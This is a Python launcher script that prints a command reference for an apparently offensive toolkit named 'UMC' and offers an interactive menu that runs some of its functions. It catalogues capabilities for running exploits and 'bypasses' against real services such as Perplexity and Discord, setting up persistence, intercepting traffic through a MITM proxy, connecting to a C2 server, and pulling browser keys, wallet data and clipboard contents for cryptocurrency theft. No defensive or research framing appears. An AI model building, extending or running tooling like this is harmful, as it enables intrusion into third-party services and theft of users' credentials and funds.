#!/usr/bin/env python3
"""
UMC QUICK COMMAND REFERENCE
Run this script to see all available commands
"""

from colorama import Fore, Style, init
init(autoreset=True)

print(f"\n{Fore.MAGENTA}{'='*80}{Style.RESET_ALL}")
print(f"{Fore.MAGENTA}  UMC COMMAND QUICK REFERENCE{Style.RESET_ALL}")
print(f"{Fore.MAGENTA}{'='*80}{Style.RESET_ALL}\n")

commands = {
    "UMC (Main Controller)": [
        ("python ultimate_unified_master_controller.py", "Initialize and run UMC"),
        ("python umc_tui.py", "Run UMC with TUI interface"),
        ("umc.start_autonomous_service()", "Start as persistent service"),
        ("umc.discover_targets()", "Discover and score targets"),
        ("umc.execute_exploit('Perplexity')", "Execute exploit on target"),
    ],
    "Master Bypass Controller": [
        ("python master_bypass_controller.py", "Run Master Controller"),
        ("mbc.execute_comprehensive_bypass(['Perplexity'])", "Execute bypass"),
        ("mbc.establish_persistence()", "Setup persistence"),
        ("mbc.setup_network_interception()", "Start MITM proxy"),
        ("mbc.establish_c2_connection()", "Connect to C2 server"),
    ],
    "Crypto Master": [
        ("python -m plugins.crypto_master --mode browser", "Extract browser keys"),
        ("python -m plugins.crypto_master --mode wallet --wallet-addresses 0x...", "Scan live wallets"),
        ("python -m plugins.crypto_master --mode monitor", "Monitor clipboard"),
        ("python -m plugins.crypto_master --mode aggressive", "All extraction methods"),
    ],
    "Universal Bypass Library": [
        ("ubl.execute_comprehensive_bypass('Perplexity')", "Single execution method"),
        ("ubl.get_available_vectors('Discord')", "Get exploit vectors"),
    ],
    "Database Operations": [
        ("db.store_target({...})", "Store target"),
        ("db.store_finding({...})", "Store finding"),
        ("db.query_targets({'target_name': 'Perplexity'})", "Query targets"),
        ("db.get_statistics()", "Get stats"),
    ],
    "Network Interception": [
        ("obi.setup_proxy_server()", "Start MITM proxy (requires mitmproxy)"),
        ("obi.start_interception()", "Begin intercepting traffic"),
    ],
}

for category, cmds in commands.items():
    print(f"\n{Fore.CYAN}{category}{Style.RESET_ALL}")
    print(f"{Fore.CYAN}{'-'*60}{Style.RESET_ALL}")
    for cmd, desc in cmds:
        print(f"  {Fore.GREEN}{cmd:<50}{Style.RESET_ALL} {Fore.YELLOW}{desc}{Style.RESET_ALL}")

print(f"\n{Fore.MAGENTA}{'='*80}{Style.RESET_ALL}")
print(f"{Fore.YELLOW}For complete command reference, see: UMC_COMMAND_REFERENCE.md{Style.RESET_ALL}")
print(f"{Fore.MAGENTA}{'='*80}{Style.RESET_ALL}\n")

# Interactive mode
print(f"{Fore.CYAN}Would you like to run a command? (y/n): {Style.RESET_ALL}", end="")
try:
    choice = input().strip().lower()
    if choice == 'y':
        print(f"\n{Fore.GREEN}Available quick commands:{Style.RESET_ALL}")
        print(f"  1. Initialize UMC")
        print(f"  2. Discover targets")
        print(f"  3. Execute exploit on Perplexity")
        print(f"  4. Start autonomous service")
        print(f"  5. Exit")
        
        cmd_choice = input(f"\n{Fore.CYAN}Select (1-5): {Style.RESET_ALL}").strip()
        
        if cmd_choice == '1':
            print(f"\n{Fore.GREEN}Running: Initialize UMC{Style.RESET_ALL}")
            from ultimate_unified_master_controller import UltimateUnifiedMasterController
            umc = UltimateUnifiedMasterController()
            print(f"{Fore.GREEN}UMC initialized successfully!{Style.RESET_ALL}")
            
        elif cmd_choice == '2':
            print(f"\n{Fore.GREEN}Running: Discover targets{Style.RESET_ALL}")
            from ultimate_unified_master_controller import UltimateUnifiedMasterController
            umc = UltimateUnifiedMasterController()
            targets = umc.discover_targets()
            print(f"{Fore.GREEN}Discovered {len(targets)} targets{Style.RESET_ALL}")
            
        elif cmd_choice == '3':
            print(f"\n{Fore.GREEN}Running: Execute exploit on Perplexity{Style.RESET_ALL}")
            from ultimate_unified_master_controller import UltimateUnifiedMasterController
            umc = UltimateUnifiedMasterController()
            result = umc.execute_exploit('Perplexity')
            print(f"{Fore.GREEN}Result: {result.get('success', False)}{Style.RESET_ALL}")
            
        elif cmd_choice == '4':
            print(f"\n{Fore.GREEN}Starting autonomous service...{Style.RESET_ALL}")
            print(f"{Fore.YELLOW}Press Ctrl+C to stop{Style.RESET_ALL}")
            from ultimate_unified_master_controller import UltimateUnifiedMasterController
            umc = UltimateUnifiedMasterController()
            try:
                umc.start_autonomous_service()
            except KeyboardInterrupt:
                print(f"\n{Fore.YELLOW}Service stopped{Style.RESET_ALL}")
                
except (EOFError, KeyboardInterrupt):
    print(f"\n{Fore.YELLOW}Exiting...{Style.RESET_ALL}")

